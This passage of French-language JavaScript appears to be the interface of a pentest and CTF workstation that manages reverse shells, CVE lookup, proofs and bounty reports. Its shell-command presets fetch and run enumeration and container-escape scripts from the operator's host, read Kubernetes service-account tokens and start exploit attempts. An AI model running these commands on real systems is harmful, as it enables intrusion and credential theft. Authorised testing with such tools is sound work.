  if (!dlg.open) dlg.showModal();
  try {
    const data = await api(`/api/workspaces/${S.ws}/shells/${s.id}/history`);
    const upgrades = data.upgrade || [];
    const hist = [...(data.history || [])].reverse();
    body.replaceChildren(
      h("div", { class: "panel" },
        h("h4", {}, `Stabilisation / upgrade TTY (${s.name} · ${s.os})`),
        h("ul", { class: "cmds" }, upgrades.map((u) => h("li", {},
          h("strong", { class: "small" }, u.label),
          h("code", {}, u.cmd),
          h("button", { class: "ghost small", onclick: () => copy(u.cmd) }, "Copier"),
          s.alive ? h("button", { class: "small", onclick: () => { sendStdin(u.cmd + "\n"); toast(`Envoyé : ${u.label}`); dlg.close(); } }, "Envoyer") : null)))),
      h("div", { class: "panel" },
        h("h4", {}, `Historique des commandes (${hist.length})`),
        hist.length
          ? h("ul", { class: "cmds" }, hist.map((e) => h("li", {},
              h("span", { class: "badge" }, e.ok ? "ok" : (e.timed_out ? "timeout" : "err")),
              h("code", {}, e.cmd),
              h("span", { class: "muted small" }, `${e.elapsed_ms || 0} ms`),
              h("button", { class: "ghost small", onclick: () => copy(e.cmd) }, "Copier"),
              s.alive ? h("button", { class: "ghost small", onclick: () => { sendStdin(e.cmd + "\n"); dlg.close(); } }, "Relancer") : null)))
          : h("p", { class: "muted small" }, "Aucune commande enregistrée via exec sur cette session pour l'instant.")));
  } catch (e) {
    body.replaceChildren(h("p", { class: "error" }, e.message));
  }
}

function showFlagBanner(msg) {
  const box = $("#flag-banner");
  if (!box || !msg || !msg.flag) return;
  const label = msg.kind === "root" ? "root.txt" : msg.kind === "user" ? "user.txt" : "Flag CTF";
  box.hidden = false;
  box.replaceChildren(
    h("span", {}, `🏁 Flag détecté (${label}) : `),
    h("code", {}, msg.flag),
    h("button", { class: "small", onclick: async () => {
      try {
        await api(`/api/workspaces/${S.ws}/journal`, {
          method: "POST",
          body: { kind: "flag", text: label, detail: msg.flag, phase: msg.kind === "root" ? "post" : "access", job: msg.job || "" },
        });
        toast(`Flag ${label} enregistré dans le journal`);
        box.hidden = true;
        await refreshState();
      } catch (e) { toast(e.message, true); }
    } }, "🏁 Enregistrer le flag"),
    h("button", { class: "ghost small", onclick: () => copy(msg.flag) }, "Copier"),
    h("button", { class: "ghost small", onclick: () => { box.hidden = true; }, title: "Fermer" }, "✕"));
}

function newListener() {
  const tool = S.reg.tools.find((t) => t.id === "listener");
  if (!tool) return toast("Outil « listener » introuvable", true);
  // Port déjà pris par un listener en écoute : on propose le suivant (4445, 4446…)
  runDialog(tool, SH.port ? { lport: String(SH.port) } : {});
}

function renderShells() {
  const box = $("#shells");
  box.hidden = !SH.list.length;
  if (!SH.list.length) { box.replaceChildren(); return; }
  const cur = shellOf(S.job);
  const chips = SH.list.map((s) => h("button", { type: "button",
    class: `shell-chip${s.id === S.job ? " viewed" : ""}${s.alive ? "" : " dead"}${s.active ? " target" : ""}`,
    title: `${s.alive ? "Shell en vie" : "Shell terminé (" + s.status + ")"} · ${s.tool_name}`
      + `${s.port ? " · port " + s.port : ""}${s.host ? " · " + s.host : ""}`
      + `${s.active ? "\nCible des boutons « Lancer »" : ""}\n${s.command}`,
    onclick: () => selectShell(s.id) },
    h("span", { class: "dot" }), s.name, s.os === "windows" ? " 🪟" : ""));
  const osBtn = (os, label) => h("button", { type: "button", class: `seg-btn${cur && cur.os === os ? " active ctf" : ""}`,
    onclick: () => setShellOs(cur, os) }, label);
  box.replaceChildren(...[
    h("span", { class: "muted small" }, `Shells (${SH.alive} en vie)`),
    ...chips,
    h("button", { type: "button", class: "ghost small", title: "Nouveau listener (port libre proposé) : un shell de plus, en parallèle",
      onclick: newListener }, "+ Shell"),
    cur ? h("button", { type: "button", class: "ghost small", title: "Nommer cette session (« conteneur web », « DC01 »)",
      onclick: () => renameShell(cur) }, "✏️ Nommer") : null,
    cur ? h("button", { type: "button", class: "ghost small", title: "Historique des commandes et upgrade TTY",
      onclick: () => shellHistoryDialog(cur) }, "📜 Historique / TTY") : null,
    cur ? h("span", { class: "seg" }, osBtn("linux", "Linux"), osBtn("windows", "Windows")) : null,
    h("span", { class: "muted small" }, activeShell() ? `« Lancer » → ${activeShell().name}` : "aucun shell en vie"),
  ].filter(Boolean));
}

function consoleSize() {
  const c = $("#console");
  const probe = h("span", {}, "M".repeat(20)); c.append(probe);
  const w = probe.getBoundingClientRect().width / 20 || 8, hgt = probe.getBoundingClientRect().height || 18;
  probe.remove();
  return { cols: Math.max(80, Math.floor((c.clientWidth - 16) / w)), rows: Math.max(24, Math.floor((c.clientHeight - 16) / hgt)) };
}

function shellCommands() {
  const lh = S.state.lhost || S.lhost || "LHOST", port = S.reg.defaults.http_port || "8000";
  const base = `http://${lh}:${port}`;
  const { rows, cols } = consoleSize();
  if (shellOs() === "windows") return [
    ["Qui suis-je", "whoami /all & hostname & ipconfig", "Utilisateur, privilèges (SeImpersonate…), réseau"],
    ["PowerShell", "powershell -nop -ep bypass", "Passer de cmd à PowerShell"],
    ["winPEAS", `powershell -c "iwr ${base}/winPEASx64.exe -OutFile $env:TEMP\\wp.exe; & $env:TEMP\\wp.exe"`,
      `Télécharge winPEAS depuis « Servir linpeas/winpeas » (${base}) et le lance`],
    ["Ctrl-C", "\x03", "Envoie Ctrl-C au programme en cours"],
  ];
  return [
    ["1. PTY python3", `python3 -c 'import pty; pty.spawn("/bin/bash")'`, "Vrai terminal : su, sudo, ssh deviennent utilisables"],
    ["PTY script", "script -qc /bin/bash /dev/null", "Si python3 n'est pas sur la cible"],
    ["2. TERM + taille", `export TERM=xterm-256color SHELL=/bin/bash; stty rows ${rows} cols ${cols}`, "Couleurs, clear, nano/vim à la bonne taille (après le PTY)"],
    ["Qui suis-je", "id; hostname; uname -a; (ip -br a || ifconfig) 2>/dev/null; sudo -n -l 2>/dev/null", "Utilisateur, groupes, noyau, réseau, sudo sans mot de passe"],
    ["linpeas", `(curl -s ${base}/linpeas.sh || wget -qO- ${base}/linpeas.sh) | sh`,
      `Télécharge linpeas depuis « Servir linpeas/winpeas » (${base}) et le lance ; filtre ensuite avec Importants`],
    ["Conteneur ?", "ls -la /.dockerenv 2>/dev/null; grep -qaE 'docker|kubepods|containerd' /proc/1/cgroup && echo '[!] dans un conteneur'; "
      + "ls -la /var/run/docker.sock /run/containerd/containerd.sock 2>/dev/null; ls /var/run/secrets/kubernetes.io/serviceaccount 2>/dev/null && echo '[!] pod Kubernetes'; "
      + "capsh --print 2>/dev/null | grep -i current; env | grep -i kube",
      "Docker ou Kubernetes ? Socket Docker monté, jeton de compte de service, capacités (cap_sys_admin = évasion probable)"],
    ["deepce", `(curl -s ${base}/deepce.sh || wget -qO- ${base}/deepce.sh) | sh`,
      `Évasion de conteneur Docker : télécharge deepce.sh depuis « Servir linpeas/winpeas » (${base}) et le lance`],
    ["CDK", `(curl -so /tmp/cdk ${base}/cdk || wget -qO /tmp/cdk ${base}/cdk) && chmod +x /tmp/cdk && /tmp/cdk evaluate`,
      `Docker et Kubernetes : CDK (binaire « cdk » dans le dossier servi, ${base}) cherche les failles du conteneur`],
    ["Jeton K8s", "cat /var/run/secrets/kubernetes.io/serviceaccount/token; echo; cat /var/run/secrets/kubernetes.io/serviceaccount/namespace",
      "Jeton du compte de service du pod : colle-le dans « API Kubernetes (kubectl) » (Énumération) pour voir ses droits"],
    ["Ctrl-C", "\x03", "Envoie Ctrl-C (seulement après le PTY, sinon le shell meurt)"],
  ];
}

function renderShellTools(job) {
  const box = $("#shell-tools");
  const show = !!job && job.status === "running" && SHELL_TOOLS.has(job.tool);
  box.hidden = !show;
  if (!show) return;
  // Le choix Linux / Windows appartient à la session (barre « Shells » au-dessus) :
  // deux shells ouverts peuvent viser deux OS différents.
  box.replaceChildren(
    ...shellCommands().map(([label, cmd, why]) => h("button", { type: "button", class: "ghost small", title: `${why}\n\n${cmd === "\x03" ? "Ctrl-C" : cmd}`,
      onclick: () => { sendStdin(cmd === "\x03" ? "\x03" : cmd + "\n"); $("#stdin").focus(); } }, label)));
}

async function selectJob(id) {
  const ws = S.ws;
  S.job = id; renderJobs();
  const job = S.jobs.find((j) => j.id === id);
  $("#console-title").textContent = job ? job.command : id;
  const running = job && job.status === "running";
  $("#stdin-form").hidden = !running; $("#console-stop").hidden = !running;
  if (!running) {
    if ($("#pty-direct")) $("#pty-direct").checked = false;
    $("#console").classList.remove("pty-direct");
  }
  $("#console-ai").hidden = $("#console-triage").hidden = !aiOn();
  renderShellTools(job);
  renderShells();
  C.imp = jobImportant(job);
  // Ce qui arrive en direct pendant le chargement attend ici, puis complète le log (pos = position dans le fichier)
  const load = C.load = { queue: [] };
  let logText = running ? `$ ${job.command}\n` : "", size = 0;        // log pas encore créé
  try {
    const res = await fetch(`/api/workspaces/${ws}/jobs/${id}/log?raw=1`, { headers: { "X-Token": TOKEN } });
    if (res.ok) { logText = await res.text(); size = Number(res.headers.get("X-Log-Size")); }
  } catch { /* serveur injoignable : la suite viendra en direct */ }
  if (C.load !== load) return;
  C.load = null;
  if (S.job !== id || S.ws !== ws) return;
  consoleReset(logText);
  for (const m of load.queue) if (m.job === id && m.pos > size) consoleFeed(m.data);
  renderConsole(); scrollConsole(true);
  if (running) sendPtyResize();
}

function scrollConsole(force) {
  const c = $("#console");
  if (force || c.scrollHeight - c.scrollTop - c.clientHeight < 80) c.scrollTop = c.scrollHeight;
}

// Après une coupure : rien de ce qui s'est passé entre-temps n'a été reçu, tout est relu
async function resync() {
  syncInstalls();
  if (!S.ws) return;
  if (!S.state) return openWorkspace(S.ws);
  const ws = S.ws, viewed = S.jobs.find((j) => j.id === S.job);
  try {
    await Promise.all([refreshState({ keep: true }), refreshJobs(), refreshRuns()]);
    await refreshShells();
    // La sortie manquée du job affiché est dans son log
    if (viewed && viewed.status === "running" && S.ws === ws && S.job === viewed.id) await selectJob(viewed.id);
  } catch { /* serveur pas encore prêt : la prochaine reconnexion réessaie */ }
}

let sock, lost = false;
function connect() {
  sock = new WebSocket(`${location.protocol === "https:" ? "wss" : "ws"}://${location.host}/ws?t=${TOKEN}`);
  sock.onopen = () => { if (lost) { lost = false; resync(); } };
  sock.onmessage = async (ev) => {
    const msg = JSON.parse(ev.data);
    if (msg.type === "output" && INSTALLS.has(msg.job)) {
      const { log } = INSTALLS.get(msg.job); log.append(msg.data.replace(ANSI, "")); log.scrollTop = log.scrollHeight;
    } else if (msg.type === "job" && INSTALLS.has(msg.job.id) && msg.job.status !== "running") {
      await finishInstall(msg.job);
    } else if (msg.type === "output" && msg.job === S.job) {
      if (C.load) C.load.queue.push(msg);
      else { consoleFeed(msg.data); scheduleConsole(); }
    } else if (msg.type === "job" && msg.job.workspace === S.ws) {
      const i = S.jobs.findIndex((j) => j.id === msg.job.id);
      if (i >= 0) S.jobs[i] = msg.job; else S.jobs.unshift(msg.job);
      renderJobs();
      if (msg.job.status !== "running" || i < 0) scheduleDash();
      if (msg.job.id === S.job) {
        const running = msg.job.status === "running";
        $("#stdin-form").hidden = !running; $("#console-stop").hidden = !running;
        if (!running) {
          if ($("#pty-direct")) $("#pty-direct").checked = false;
          $("#console").classList.remove("pty-direct");
        }
        renderShellTools(msg.job);
      }
      // Shell reçu ou shell perdu : la barre des sessions et la cible des
      // boutons « Lancer » suivent (le serveur bascule sur une session en vie).
      if (SHELL_TOOLS.has(msg.job.tool)) refreshShells();
    } else if (msg.type === "playbook" && msg.run.workspace === S.ws) {
      const wasRunning = !!running();
      upsertRun(msg.run);
      if (wasRunning !== !!running()) render({ keep: true });
      else scheduleDash();
    } else if (msg.type === "shell_connected" && msg.workspace === S.ws) {
      toast(`Shell connecté : ${msg.info || msg.job}`);
      refreshShells();
    } else if (msg.type === "flag_detected" && msg.workspace === S.ws) {
      showFlagBanner(msg);
      toast(`🏁 Flag détecté (${msg.kind || "flag"}) dans le shell !`);
    } else if (msg.type === "jobs" && msg.workspace === S.ws) {
      await refreshJobs();
    } else if (msg.type === "state" && msg.workspace === S.ws) {
      await refreshState({ keep: true });
    }
  };
  sock.onclose = (ev) => { lost = true; if (ev.code !== 4401) setTimeout(connect, 1500); };
}

// ── Blocs spécifiques aux phases ──────────────────────────────────────────────
const R = { sort: { key: "confidence", dir: 1 }, q: "", source: "", status: new Set(), showAll: false, where: "", limit: 0, top: 0 };
const R_PAGE = 200;                              // lignes affichées d'un coup : au-delà, la page se fige
const byText = new Intl.Collator("fr", { numeric: true });
const CONF_ORDER = { "confirmé": 0, "probable": 1, "à vérifier": 2, "écarté": 3 };
const CONF_CLASS = { "confirmé": "c-ok", "probable": "c-prob", "à vérifier": "c-verify", "écarté": "c-off" };

async function verifyCve(f, all = false) {
  try {
    const r = await api(`/api/workspaces/${S.ws}/cves/verify`, { method: "POST",
      body: all ? { all: true } : { cve: f.cve, host: f.host, port: f.port } });
    toast(`${r.jobs.length} vérification(s) lancée(s)` + (r.errors.length ? ` · ${r.errors.join(" ; ")}` : ""));
    await refreshJobs();
    if (!all && r.jobs[0]) selectJob(r.jobs[0].id);
  } catch (e) { toast(e.message, true); }
}

async function lookupCves(force = false) {
  try {
    const r = await api(`/api/workspaces/${S.ws}/cves/lookup?force=${force}`, { method: "POST" });
    toast(r.started ? `Recherche des CVE sur le NVD (${r.products} produit(s))…` : "Recherche déjà en cours");
    await refreshState();
  } catch (e) { toast(e.message, true); }
}

function cveStatusBar() {
  const st = S.state, l = st.cve_lookup || {};
  const apps = st.webapps || [];
  const versioned = st.services.filter((s) => s.version).length + apps.length;
  if (!versioned && !l.status) return null;
  const when = l.at ? new Date(l.at * 1000).toLocaleTimeString("fr-FR", { hour: "2-digit", minute: "2-digit" }) : "";
  const cls = { ok: "ok", running: "run", offline: "warn", partial: "warn" }[l.status] || "";
  const text = l.status === "running" ? `⏳ ${l.message}`
    : l.status ? `${l.status === "ok" ? "✓" : "⚠"} ${l.message}${when ? ` (${when})` : ""}`
    : `${versioned} service(s) ou appli(s) web avec une version : CVE pas encore recherchées.`;
  const bar = h("div", { class: `cve-bar ${cls}` },
    h("span", { class: "grow", title: (l.errors || []).join("\n") }, "CVE du ", h("a", { href: "https://nvd.nist.gov/", target: "_blank", rel: "noreferrer" }, "NVD"), " · ", text),
    h("button", { class: "ghost small", disabled: l.status === "running", title: "Ignore le cache de 24 h",
      onclick: () => lookupCves(true) }, l.status ? "Rechercher à nouveau" : "Rechercher les CVE"));
  if (!apps.length) return bar;
  // Applis web reconnues (WhatWeb, httpx, « Versions des applis web ») : leurs CVE sont cherchées aussi
  return h("div", {}, bar, h("div", { class: "webapps small" }, h("span", { class: "muted" }, "Applis web : "),
    apps.map((a) => h("span", { class: "badge webapp", title: `${a.url} · vu par ${a.source}${a.extra ? ` · ${a.extra}` : ""}` },
      `${a.name} ${a.version}`, h("span", { class: "muted" }, ` ${a.host}${[80, 443].includes(a.port) ? "" : `:${a.port}`}`)))));
}

// ── Détails NVD d'une CVE : description, CVSS, CWE, références ───────────────
const REF_GROUPS = [["Exploits", (t) => t.includes("Exploit")], ["Correctifs", (t) => t.includes("Patch")],
  ["Avis", (t) => t.some((x) => /Advisory|Mitigation/.test(x))], ["Autres liens", () => true]];

function cvssCalcUrl(vector) {
  const m = /^CVSS:(3\.[01]|4\.0)\//.exec(vector || "");
  if (m) return m[1] === "4.0" ? `https://www.first.org/cvss/calculator/4.0#${vector}` : `https://www.first.org/cvss/calculator/${m[1]}#${vector}`;
  return "";
}

function cveDetails(f) {
  const refs = f.refs || [];
  const left = [...refs];
  const groups = REF_GROUPS.map(([label, test]) => {
    const items = left.filter((r) => test(r.tags || []));
    items.forEach((r) => left.splice(left.indexOf(r), 1));
    return [label, items];
  }).filter(([, items]) => items.length);
  const calc = cvssCalcUrl(f.cvss_vector);
  $("#xpl-title").textContent = f.cve;
  const cwes = (f.cwes || []).flatMap((c, i) => [i ? ", " : "",
    h("a", { href: `https://cwe.mitre.org/data/definitions/${c.replace("CWE-", "")}.html`, target: "_blank", rel: "noreferrer" }, c)]);
  const blocks = [
    h("p", { class: "small muted" }, f.target ? `Touché : ${f.target}` : "", f.confidence ? ` · ${f.confidence}` : ""),
    h("p", { class: "cve-desc" }, f.description || f.title),
    h("p", { class: "small" },
      f.score != null ? h("span", { class: `cvss ${f.score >= 9 ? "crit" : f.score >= 7 ? "high" : f.score >= 4 ? "med" : "low"}` }, f.score.toFixed(1)) : "CVSS inconnu",
      f.cvss_vector ? [" ", calc ? h("a", { href: calc, target: "_blank", rel: "noreferrer", title: "Calculatrice CVSS du FIRST" }, h("code", {}, f.cvss_vector)) : h("code", {}, f.cvss_vector)] : null,
      f.kev ? h("span", { class: "badge kev" }, "🔥 exploitée (CISA KEV)") : null),
    cwes.length ? h("p", { class: "small" }, "Faiblesse : ", ...cwes) : null,
    ...groups.map(([label, items]) => h("div", { class: "cve-refs" }, h("h4", {}, `${label} (${items.length})`),
      h("ul", {}, items.map((r) => h("li", {},
        /^https?:\/\//i.test(r.url) ? h("a", { href: r.url, target: "_blank", rel: "noreferrer" }, r.url) : r.url,
        (r.tags || []).map((t) => h("span", { class: "badge ref-tag" }, t))))))),
    refs.length ? null : h("p", { class: "small muted" }, "Pas de détail enregistré : relance « Rechercher à nouveau » pour les récupérer."),
    h("p", { class: "small" }, h("a", { href: f.url, target: "_blank", rel: "noreferrer" }, "Fiche complète sur le NVD"))];
  $("#xpl-body").replaceChildren(...blocks.filter((x) => x != null));
  if (!$("#dlg-exploit").open) $("#dlg-exploit").showModal();
}

// ── Scripts d'une CVE : vérification (.sh) et exploit public (Exploit-DB) ─────
const EDB_RE = /exploit-db\.com\/(?:exploits|download)\/(\d{1,7})|\bEDB-(\d{1,7})\b/g;
const edbIds = (f) => [...new Set([...`${f.exploit || ""} ${f.url || ""} ${f.detail || ""}`.matchAll(EDB_RE)].map((m) => m[1] || m[2]))];

const BOUNTY_SOURCES = new Set(["manuel", "nuclei", "urls", "arjun", "takeover", "js", "ab", "verif", "upload", "graphql"]);

// ── Preuves liées ───────────────────────────────────────────────────────────

const findingRef = (f) => ({ source: f.source, title: f.title, url: f.url || "", host: f.host || "", port: f.port ?? null });
// Machine d'un résultat nmap : « … sur le port 80 » ne dit pas laquelle, sur un réseau
const nmapPlace = (f) => f.source === "nmap" && f.host && !f.title.includes(f.host)
  ? (f.port ? `${f.host.includes(":") ? `[${f.host}]` : f.host}:${f.port}` : f.host) : "";
const sameFinding = (a, b) => JSON.stringify(findingRef(a)) === JSON.stringify(findingRef(b));

/** Les preuves d'un résultat : voir, ouvrir l'origine, retirer. */
async function proofsDialog(f) {
  const ws = S.ws;
  const list = [];
  for (const p of f.proofs || []) {
    try { list.push(await api(`/api/workspaces/${ws}/proofs/${p.id}`)); } catch (e) { toast(e.message, true); }
  }
  const reopen = async () => {
    await refreshState();
    const again = S.state.findings.find((x) => sameFinding(x, f));
    if (again) proofsDialog(again); else $("#dlg-exploit").close();
  };
  const console_ = (id) => S.jobs.some((j) => j.id === id)
    ? h("button", { class: "ghost small", onclick: () => { $("#dlg-exploit").close(); selectJob(id); } }, "Ouvrir la console") : null;
  const block = (label, text) => text ? [h("h4", {}, label), h("pre", { class: "xpl-code proof-text" }, text)] : [];
  const item = (p) => {
    const [kind, id] = (p.ref || "").split(":");
    return h("div", { class: "proof" },
      h("div", { class: "row left wrap" }, h("strong", { class: "grow proof-title" }, p.title), h("span", { class: "muted small" }, jWhen(p.ts)),
        kind === "job" ? console_(id) : null,
        h("button", { class: "ghost small", title: "Détacher cette preuve du résultat", onclick: async () => {
          if (!confirm("Retirer cette preuve du résultat ?")) return;
          try { await api(`/api/workspaces/${ws}/proofs/${p.id}`, { method: "DELETE" }); await reopen(); } catch (e) { toast(e.message, true); } } }, "Retirer")),
      ...block("Commande", p.command), ...block("Requête", p.request), ...block("Réponse", p.response), ...block("Extrait de la sortie", p.text));
  };
  $("#xpl-title").textContent = "Preuves liées";
  $("#xpl-body").replaceChildren(...[
    h("p", {}, h("strong", {}, f.title), f.url && f.source !== "cve" ? h("span", { class: "muted small" }, ` ${f.url}`) : null),
    f.job ? h("div", { class: "row left wrap" }, h("span", { class: "muted small" }, "Trouvé par : ",
      (S.jobs.find((j) => j.id === f.job) || {}).tool_name || f.job), console_(f.job)) : null,
    ...list.map(item),
    list.length ? null : h("p", { class: "muted" }, "Aucune preuve liée. Dans le Repeater, envoie la requête puis « 🔗 Lier à un résultat ». Dans la console, sélectionne les lignes utiles puis « 🔗 Preuve »."),
    h("div", { class: "row left wrap" },
      list.length ? h("p", { class: "muted small grow" }, "Copies gardées telles quelles ici ; les rapports masquent cookies et jetons de session.") : null,
      f.source === "manuel" ? h("button", { class: "ghost small", onclick: async () => {
        if (!confirm("Supprimer ce résultat et ses preuves ?")) return;
        try { await api(`/api/workspaces/${ws}/findings/remove`, { method: "POST", body: findingRef(f) }); await reopen(); toast("Résultat supprimé"); }
        catch (e) { toast(e.message, true); } } }, "🗑 Supprimer ce résultat") : null)].filter(Boolean));
  if (!$("#dlg-exploit").open) $("#dlg-exploit").showModal();
}

/** Lie une preuve ({ repeater } ou { job, text }) à un nouveau résultat ou à un résultat existant. */
function linkProof(origin, url = "") {
  const ws = S.ws;
  const link = async (to) => {
    try {
      await api(`/api/workspaces/${ws}/proofs`, { method: "POST", body: { ...origin, ...to } });
      $("#dlg-exploit").close(); toast(to.new ? "Vulnérabilité notée, preuve liée" : "Preuve liée au résultat"); await refreshState();
    } catch (e) { toast(e.message, true); }
  };
  const title = h("input", { class: "grow proof-new", maxlength: 300, placeholder: "ex : injection SQL sur /login", autocomplete: "off" });
  const sev = h("select", { title: "Sévérité" }, [["", "Sévérité : à évaluer"], ["critical", "Critique"], ["high", "Haute"], ["medium", "Moyenne"], ["low", "Basse"], ["info", "Information"]]
    .map(([v, l]) => h("option", { value: v }, l)));
  const create = () => title.value.trim() ? link({ new: { title: title.value.trim(), severity: sev.value, url } }) : toast("Donne un titre", true);
  title.onkeydown = (e) => { if (e.key === "Enter") create(); };
  const known = S.state.findings.filter((f) => f.confidence !== "écarté");
  const flt = h("input", { placeholder: "Filtrer les résultats…", class: "proof-filter" });
  const ul = h("ul", { class: "proof-pick" });
  const draw = () => {
    const q = flt.value.toLowerCase();
    const hits = known.filter((f) => `${f.source} ${f.title} ${f.url} ${f.target || ""} ${nmapPlace(f)}`.toLowerCase().includes(q));
    ul.replaceChildren(...hits.slice(0, 40).map((f) => h("li", {}, h("button", { class: "ghost", onclick: () => link({ finding: findingRef(f) }) },
      h("span", { class: `badge src-${f.source}` }, f.source), " ", f.title,
      h("span", { class: "muted small" }, ` ${f.source === "cve" ? f.target || "" : f.url || nmapPlace(f)}`)))),
    hits.length > 40 ? h("li", { class: "muted small" }, `… et ${hits.length - 40} autres : filtre pour les voir`) : hits.length ? "" : h("li", { class: "muted small" }, "Aucun résultat ne correspond."));
  };
  flt.oninput = draw; draw();
  $("#xpl-title").textContent = "Lier cette preuve";
  $("#xpl-body").replaceChildren(...[
    h("h4", {}, "Nouvelle vulnérabilité"),
    h("div", { class: "row left wrap" }, title, sev, h("button", { onclick: create }, "Noter et lier")),
    known.length ? h("h4", {}, "Ou un résultat existant") : null, known.length ? flt : null, known.length ? ul : null].filter(Boolean));
  if (!$("#dlg-exploit").open) $("#dlg-exploit").showModal();
  title.focus();
}

async function bountyReport(f) {
  try {
    const text = await api(`/api/workspaces/${S.ws}/findings/report`, { method: "POST",
      body: findingRef(f) });
    const name = `rapport-${f.source}-${(f.title.replace(/[^A-Za-z0-9]+/g, "-").replace(/^-|-$/g, "").slice(0, 40) || "resultat")}.md`;
    $("#xpl-title").textContent = "Brouillon de rapport bug bounty";
    $("#xpl-body").replaceChildren(
      h("p", { class: "muted small" }, (f.proofs || []).length
        ? "Les preuves liées sont incluses, cookies et jetons de session masqués. Relis les réponses (données d'autres personnes), complète l'impact et vérifie le scope avant d'envoyer."
        : "Aucune preuve liée : ajoute-en une depuis le Repeater ou la console, puis rouvre ce rapport. Reproduis à la main et vérifie le scope avant d'envoyer."),
      h("div", { class: "row left" },
        h("button", { class: "small", onclick: () => triggerBlobDownload(new Blob([text], { type: "text/markdown" }), name) }, "Télécharger (.md)"),
        h("button", { class: "ghost small", onclick: () => copy(text) }, "Copier"),
        h("button", { class: "ghost small", title: "L'ajouter à « Mes rapports » pour suivre son statut et sa prime",
          onclick: () => submissionDialog({ title: f.title, severity: f.severity || "", finding: `${f.source}:${f.title}`, status: "brouillon" }) }, "📌 Suivre ce rapport"),
        aiOn() ? h("button", { class: "ghost small", title: "Mode IA : réécrire le résumé et l'impact, marquer ce qui manque (sans rien inventer)",
          onclick: () => { $("#dlg-exploit").close(); aiAsk({ kind: "report", ...findingRef(f) }); } }, "🤖 Améliorer avec l'IA") : null),
      h("pre", { class: "xpl-code report-md" }, text));
    if (!$("#dlg-exploit").open) $("#dlg-exploit").showModal();
  } catch (e) { toast(e.message, true); }
}

/** Actions d'un résultat, la plus utile d'abord : deux boutons sur la ligne, le reste dans « ⋯ ». */
function findingActions(f) {
  const cve = f.source === "cve";
  const ids = cve || f.source === "searchsploit" ? edbIds(f).slice(0, 3) : [];
  const report = BOUNTY_SOURCES.has(f.source) || (S.state.mode === "bounty" && f.source !== "searchsploit");
  const proofs = (f.proofs || []).length;
  const btn = (label, title, onclick, cls = "") => h("button", { class: `ghost small ${cls}`.trim(), title, onclick }, label);
  const proof = btn(`🔗 Preuve${proofs > 1 ? "s" : ""}${proofs ? ` (${proofs})` : ""}`,
    proofs ? "Voir les preuves liées : requête et réponse, ou commande et sortie" : "Aucune preuve liée pour l'instant",
    () => proofsDialog(f), proofs ? "has-proof" : "");
  const all = [
    proofs ? proof : null,
    f.checkable && f.confidence !== "confirmé" ? btn("✔ Vérifier", "Lancer la commande de vérification", () => verifyCve(f)) : null,
    cve ? btn("🎯 Adapter l'exploit", "Choisir et adapter l'exploit : modules Metasploit prêts à coller, exploits publics à copier", () => accessDialog(f)) : null,
    cve && f.cve ? btn("🗄️ PoC GitHub", "PoC de cette CVE : ton placard, et la recherche sur GitHub", () => placardDialog(f)) : null,
    ...ids.map((id) => btn(`⬇ Exploit EDB-${id}`, "Copier l'exploit depuis Exploit-DB (copie locale de searchsploit) dans le workspace", () => fetchExploit(id))),
    report ? btn("📝 Rapport", "Brouillon de rapport (HackerOne, YesWeHack, Intigriti)", () => bountyReport(f)) : null,
    /^https?:\/\//i.test(f.url || "") ? btn("🔁 Repeater", "Ouvrir cette URL dans le Repeater HTTP pour la modifier et la renvoyer",
      () => repeaterDialog(f.request && f.request.url ? { ...f.request } : { method: "GET", url: f.url, headers: "", body: "" })) : null,
    cve ? btn("ⓘ Détails", "Description complète, vecteur CVSS, CWE et liens du NVD (avis, correctifs, exploits)", () => cveDetails(f)) : null,
    proofs ? null : proof,
    aiOn() ? btn("🤖 Analyser", "Mode IA : faux positif ? comment le vérifier à la main ? impact ?", () => aiAsk({ kind: "finding", ...findingRef(f) })) : null,
    cve && f.checkable ? btn("⬇ Vérification .sh", "Script bash qui lance la vérification (ne fait que tester)",
      () => download(`/api/workspaces/${S.ws}/cves/check.sh?cve=${encodeURIComponent(f.cve)}&host=${encodeURIComponent(f.host)}&port=${f.port}`,
        `verif-${f.cve}-${f.host}-${f.port}.sh`)) : null].filter(Boolean);
  if (all.length <= 3) return h("span", { class: "script-btns" }, all);
  const more = h("button", { class: "ghost small", title: "Autres actions", "aria-label": "Autres actions", "aria-haspopup": "menu", "aria-expanded": "false" }, "⋯");
  more.onclick = () => openMenu(more, all.slice(2));
  return h("span", { class: "script-btns" }, all.slice(0, 2), more);
}

// Plan d'accès d'une faille : exploits candidats + blocs Metasploit prêts à coller.
async function accessDialog(f) {
  const dlg = $("#dlg-exploit");
  $("#xpl-title").textContent = `Adapter l'exploit — ${f.cve}`;
  $("#xpl-body").replaceChildren(h("p", { class: "muted small" }, "Analyse en cours…"));
  if (!dlg.open) dlg.showModal();
  let adv;
  try {
    adv = await api(`/api/workspaces/${S.ws}/access/advice?cve=${encodeURIComponent(f.cve)}&host=${encodeURIComponent(f.host)}&port=${f.port}`);
  } catch (e) { $("#xpl-body").replaceChildren(h("p", { class: "danger-text" }, e.message)); return; }
  const blocks = [h("p", { class: "small" }, "Cible : ", h("code", {}, adv.target),
    adv.kev ? h("span", { class: "tag" }, " exploitée dans la nature (KEV)") : null)];
  if (adv.candidates.length) {
    const tryBtn = h("button", { class: "small",
      title: "Prend le meilleur candidat de cette liste (modules Metasploit d'abord) et le lance direct" },
      "▶ Tenter l'accès");
    tryBtn.onclick = () => attemptAccess({ cve: f.cve, host: f.host, port: f.port }, tryBtn);
    blocks.push(h("div", { class: "row left" }, tryBtn));
  }
  if (adv.msf.length) {
    blocks.push(h("h4", {}, "Metasploit — prêt à coller dans msfconsole"));
    adv.msf.forEach((m) => {
      const launchBtn = h("button", { class: "small",
        title: "Ouvre msfconsole avec le module et les options déjà posés (RHOSTS, LHOST…) ; « run » reste à taper toi-même" },
        "▶ Ouvrir msfconsole");
      launchBtn.onclick = () => launchMsf(m.module, adv, launchBtn);
      blocks.push(
        h("div", { class: "row left" }, h("code", { class: "grow" }, m.module),
          launchBtn,
          h("button", { class: "ghost small", onclick: () => copy(m.resource) }, "Copier")),
        h("pre", { class: "xpl-code" }, m.resource));
    });
  }
  const others = adv.candidates.filter((c) => c.kind !== "metasploit");
  if (others.length) {
    blocks.push(h("h4", {}, "Exploits publics"));
    blocks.push(h("ul", { class: "xpl-list" }, others.map((c) => h("li", {},
      c.kind === "edb" ? h("button", { class: "ghost small", title: "Copier dans le workspace, puis l'adapter à la cible",
        onclick: () => fetchExploit(c.ref) }, `⬇ EDB-${c.ref}`) : null,
      h("span", {}, " " + c.label),
      c.url ? h("a", { href: c.url, target: "_blank", rel: "noreferrer", class: "small" }, " ↗") : null))));
  }
